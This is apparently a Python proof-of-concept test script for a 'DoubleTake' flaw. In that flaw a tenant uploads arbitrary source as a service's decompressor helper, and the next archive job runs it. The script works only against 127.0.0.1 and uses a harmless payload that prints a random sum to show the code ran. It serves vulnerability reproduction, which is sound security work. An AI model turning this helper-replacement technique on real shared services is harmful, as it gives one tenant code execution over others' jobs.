"""DoubleTake variant (untrusted helper origin): a tenant replaces the decompressor
helper and the next archive job runs it (prints a sum only if the code ran).

Single-target three-state PoC: argv[1] is the base URL (127.0.0.1 only). Prints
reproduced (exit 0), not_reproduced (exit 1) or inconclusive (exit 2).
"""
import json
import secrets
import sys
import urllib.error
import urllib.request


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else ""


def call(method, path, user=None, body=None):
    """(status, parsed JSON or text, headers) of one request to BASE; raises OSError
    when the service does not answer."""
    data = None if body is None else json.dumps(body).encode()
    headers = {"Content-Type": "application/json"} if data is not None else {}
    if user:
        headers["Authorization"] = "Bearer tok_" + user
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=headers)
    try:
        with _OPENER.open(req, timeout=10) as resp:
            status, raw, hdrs = resp.status, resp.read(), resp.headers
    except urllib.error.HTTPError as exc:
        status, raw, hdrs = exc.code, exc.read(), exc.headers
    text = raw.decode("utf-8", "replace")
    try:
        return status, json.loads(text), hdrs
    except ValueError:
        return status, text, hdrs


def attack():
    import base64
    import lzma
    a, b = secrets.randbelow(10**9) + 10**9, secrets.randbelow(10**9) + 10**9
    call("PUT", "/deploy/helper", "alice", {"source": f"print({a} + {b})\n"})
    blob = base64.b64encode(lzma.compress(b"VALID_PAYLOAD", preset=0)).decode()
    s, body, _ = call("POST", "/deploy/archive", "alice", {"archive_b64": blob})
    return s == 200 and str(a + b) in str(body.get("output", ""))


def verdict(word):
    print(word)
    sys.exit({"reproduced": 0, "not_reproduced": 1, "inconclusive": 2}[word])


def main():
    if not BASE.startswith("http://127.0.0.1:"):
        verdict("inconclusive")
    try:
        reproduced = attack()
    except (OSError, ValueError, KeyError, TypeError):
        verdict("inconclusive")
    verdict("reproduced" if reproduced else "not_reproduced")


main()
